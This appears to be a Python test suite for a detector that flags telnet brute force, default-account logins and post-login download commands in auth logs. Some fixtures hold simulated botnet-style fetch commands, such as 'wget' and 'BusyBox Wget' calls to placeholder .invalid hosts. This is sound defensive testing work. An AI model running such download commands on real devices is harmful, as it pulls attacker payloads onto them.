import contextlib
import io
import json
import tempfile
import unittest
from pathlib import Path

import detector

ROOT = Path(__file__).resolve().parents[1]
SAMPLES = ROOT / "samples"


def event(timestamp, source_ip, event_name, username="", service="telnet-simulator", **extra):
    record = {
        "timestamp": timestamp,
        "source_ip": source_ip,
        "service": service,
        "event": event_name,
    }
    if username:
        record["username"] = username
    record.update(extra)
    record["_parsed_timestamp"] = detector.parse_timestamp(timestamp)
    return record


class DetectorTests(unittest.TestCase):
    def test_positive_sample_triggers_all_three_rules(self):
        alerts, invalid_lines = detector.run_detector(SAMPLES / "positive_auth.log")
        self.assertEqual(invalid_lines, 0)
        self.assertEqual(
            {alert["rule_name"] for alert in alerts},
            {
                "TELNET_BRUTE_FORCE",
                "DEFAULT_ACCOUNT_SUCCESS",
                "POST_LOGIN_DOWNLOAD_COMMAND",
            },
        )
        self.assertEqual(len(alerts), 3)

    def test_negative_sample_triggers_no_rules(self):
        alerts, invalid_lines = detector.run_detector(SAMPLES / "negative_auth.log")
        self.assertEqual(invalid_lines, 0)
        self.assertEqual(alerts, [])

    def test_brute_force_requires_threshold_from_same_source_and_service(self):
        records = [
            event("2026-12-23T10:00:00Z", "10.0.0.1", "auth_failed"),
            event("2026-12-23T10:00:01Z", "10.0.0.2", "auth_failed"),
            event("2026-12-23T10:00:02Z", "10.0.0.1", "auth_failed", service="ssh"),
        ]
        self.assertEqual(detector.detect_telnet_brute_force(records), [])

    def test_brute_force_threshold_is_inclusive_at_60_seconds(self):
        records = [
            event("2026-12-23T10:00:00Z", "10.0.0.1", "auth_failed"),
            event("2026-12-23T10:01:00Z", "10.0.0.1", "auth_failed"),
        ]
        alerts = detector.detect_telnet_brute_force(records)
        self.assertEqual(len(alerts), 1)
        self.assertEqual(alerts[0]["attack_technique_id"], "T1110.001")
        self.assertEqual(len(alerts[0]["evidence"]), 2)

    def test_brute_force_emits_only_one_alert_per_active_burst(self):
        records = [
            event("2026-12-23T10:00:00Z", "10.0.0.1", "auth_failed"),
            event("2026-12-23T10:00:01Z", "10.0.0.1", "auth_failed"),
            event("2026-12-23T10:00:02Z", "10.0.0.1", "auth_failed"),
        ]
        self.assertEqual(len(detector.detect_telnet_brute_force(records)), 1)

    def test_default_account_requires_recent_failure_from_same_source(self):
        records = [
            event("2026-12-23T10:00:00Z", "10.0.0.1", "auth_failed"),
            event("2026-12-23T10:00:30Z", "10.0.0.2", "auth_success", username="admin"),
        ]
        self.assertEqual(detector.detect_default_account_success(records), [])

    def test_default_account_requires_failure_within_60_seconds(self):
        records = [
            event("2026-12-23T10:00:00Z", "10.0.0.1", "auth_failed"),
            event("2026-12-23T10:01:01Z", "10.0.0.1", "auth_success", username="admin"),
        ]
        self.assertEqual(detector.detect_default_account_success(records), [])

    def test_default_account_success_without_failure_does_not_alert(self):
        records = [
            event("2026-12-23T10:00:01Z", "10.0.0.1", "auth_success", username="admin"),
        ]
        self.assertEqual(detector.detect_default_account_success(records), [])

    def test_default_account_rule_is_case_insensitive(self):
        records = [
            event("2026-12-23T10:00:00Z", "10.0.0.1", "auth_failed"),
            event("2026-12-23T10:00:01Z", "10.0.0.1", "auth_success", username="ADMIN"),
        ]
        alerts = detector.detect_default_account_success(records)
        self.assertEqual(len(alerts), 1)
        self.assertEqual(alerts[0]["attack_technique_id"], "T1078.001")

    def test_download_rule_preserves_simulation_flags(self):
        records = [
            event(
                "2026-12-23T10:00:00Z",
                "10.0.0.1",
                "simulated_download_command",
                username="admin",
                command="wget http://firmware.invalid/demo.bin",
                executed=False,
                network_request_made=False,
            )
        ]
        alerts = detector.detect_download_command(records)
        self.assertEqual(len(alerts), 1)
        self.assertFalse(alerts[0]["evidence"][0]["executed"])
        self.assertFalse(alerts[0]["evidence"][0]["network_request_made"])

    def test_download_prefix_is_case_insensitive(self):
        records = [
            event(
                "2026-12-23T10:00:00Z",
                "10.0.0.1",
                "post_login_command",
                username="admin",
                command="  BusyBox\tWget http://example.invalid/file",
                executed=False,
            )
        ]
        alerts = detector.detect_download_command(records)
        self.assertEqual(len(alerts), 1)
        self.assertEqual(alerts[0]["attack_technique_id"], "T1105")

    def test_malformed_and_incomplete_lines_are_skipped(self):
        valid = json.dumps({
            "timestamp": "2026-12-23T10:00:00Z",
            "source_ip": "10.0.0.1",
            "service": "telnet-simulator",
            "event": "auth_failed",
        })
        with tempfile.TemporaryDirectory() as directory:
            input_file = Path(directory) / "mixed.log"
            input_file.write_text(valid + "\nnot-json\n{\"event\":\"auth_failed\"}\n", encoding="utf-8")
            events, invalid_lines = detector.load_events(input_file)
        self.assertEqual(len(events), 1)
        self.assertEqual(invalid_lines, 2)

    def test_alert_has_required_json_fields(self):
        records = [
            event("2026-12-23T10:00:00Z", "10.0.0.1", "auth_failed"),
            event("2026-12-23T10:00:01Z", "10.0.0.1", "auth_failed"),
        ]
        alert = detector.analyze_events(records)[0]
        self.assertEqual(
            set(alert),
            {"timestamp", "source", "rule_name", "attack_technique_id", "severity", "evidence"},
        )

    def test_cli_prints_one_json_object_per_alert(self):
        output = io.StringIO()
        errors = io.StringIO()
        with contextlib.redirect_stdout(output), contextlib.redirect_stderr(errors):
            exit_code = detector.main(["--input", str(SAMPLES / "positive_auth.log")])
        lines = output.getvalue().strip().splitlines()
        self.assertEqual(exit_code, 0)
        self.assertEqual(len(lines), 3)
        for line in lines:
            self.assertIsInstance(json.loads(line), dict)
        self.assertEqual(errors.getvalue(), "")

    def test_cli_missing_file_returns_error_code(self):
        errors = io.StringIO()
        with contextlib.redirect_stderr(errors):
            exit_code = detector.main(["--input", "this-file-does-not-exist.log"])
        self.assertEqual(exit_code, 1)
        self.assertIn("Input error:", errors.getvalue())


if __name__ == "__main__":
    unittest.main()
